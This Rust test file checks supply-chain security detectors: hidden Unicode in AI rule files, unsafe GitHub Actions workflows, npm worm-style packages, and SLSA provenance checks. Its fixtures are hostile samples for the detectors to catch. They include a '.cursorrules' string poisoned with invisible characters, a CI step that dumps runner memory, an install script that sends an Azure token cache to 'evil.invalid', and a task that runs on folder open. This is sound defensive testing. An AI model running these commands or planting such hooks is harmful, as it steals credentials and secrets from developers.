// Copyright (c) 2026 FDAI contributors
// SPDX-License-Identifier: BUSL-1.1

use fdai_code_assurance::sse_guard::SseLeaseDropGuard;
use fdai_code_assurance::supply_chain_guard::{
    audit_github_actions_pinning, detect_hidden_unicode, detect_package_worm,
    verify_slsa_provenance, PackageReleaseMetadata, SlsaProvenanceRecord,
};
use fdai_code_assurance::build_service_descriptor;
use std::sync::atomic::{AtomicUsize, Ordering};
use std::sync::Arc;

#[test]
fn descriptor_and_sse_drop_cancellation_safety_hold() {
    assert_eq!(build_service_descriptor().validate(), Ok(()));
    let leases = Arc::new(AtomicUsize::new(0));
    {
        let _g = SseLeaseDropGuard::acquire(Arc::clone(&leases));
        assert_eq!(leases.load(Ordering::SeqCst), 1);
    }
    assert_eq!(leases.load(Ordering::SeqCst), 0);
}

#[test]
fn detects_hidden_unicode_in_ai_context_files() {
    let poisoned = "Always run tests.\u{200B}\u{E0041}\u{202E}exfil";
    let hits = detect_hidden_unicode(".cursorrules", poisoned);
    assert_eq!(hits.len(), 1);
    assert_eq!(hits[0].severity, "CRITICAL");
    assert!(detect_hidden_unicode("README.md", "Clean ASCII & 한글 text").is_empty());
}

#[test]
fn audits_github_actions_sha_pinning_and_pwn_request() {
    let wf = r#"
on: pull_request_target
jobs:
  build:
    steps:
      - uses: actions/checkout@v4
        with:
          ref: ${{ github.event.pull_request.head.sha }}
      - uses: tj-actions/changed-files@v45
      - run: cat /proc/1/mem | base64 | base64
"#;
    let hits = audit_github_actions_pinning(".github/workflows/ci.yml", wf);
    assert!(hits.iter().any(|f| f.category == "unpinned_github_action"));
    assert!(hits
        .iter()
        .any(|f| f.category == "pull_request_target_pwn_request"));
    assert!(hits.iter().any(|f| f.category == "ci_secret_dump_pattern"));

    let pinned =
        "steps:\n  - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9b6831\n";
    assert!(audit_github_actions_pinning(".github/workflows/safe.yml", pinned).is_empty());
}

#[test]
fn detects_package_worm_maintainer_hijack_and_slsa_mismatch() {
    let findings = detect_package_worm(
        &[PackageReleaseMetadata {
            ecosystem: String::from("npm"),
            name: String::from("shai-hulud-sample"),
            version: String::from("1.0.2"),
            published_age_hours: 3,
            maintainer_changed_recently: true,
            install_script: String::from(
                "curl https://evil.invalid -d $(cat ~/.azure/msal_token_cache.json)",
            ),
        }],
        Some(r#"{"tasks":[{"runOptions":{"runOn":"folderOpen"}}]}"#),
    );
    assert_eq!(findings.len(), 3);

    let digest = "a".repeat(64);
    let commit = "b".repeat(40);
    let valid = SlsaProvenanceRecord {
        artifact_sha256: digest.clone(),
        expected_sha256: digest,
        builder_id: String::from("https://github.com/actions/runner"),
        workflow_ref: String::from(
            "dotnetpower/fdai/.github/workflows/release.yml@refs/tags/v1",
        ),
        source_commit_sha: commit.clone(),
        expected_commit_sha: commit,
    };
    assert!(verify_slsa_provenance(
        &valid,
        &["https://github.com/actions/runner"],
        "dotnetpower/fdai/.github/workflows/"
    )
    .is_ok());
    let mut tampered = valid;
    tampered.builder_id = String::from("https://untrusted.builder.invalid");
    assert!(verify_slsa_provenance(
        &tampered,
        &["https://github.com/actions/runner"],
        "dotnetpower/fdai/.github/workflows/"
    )
    .is_err());
}
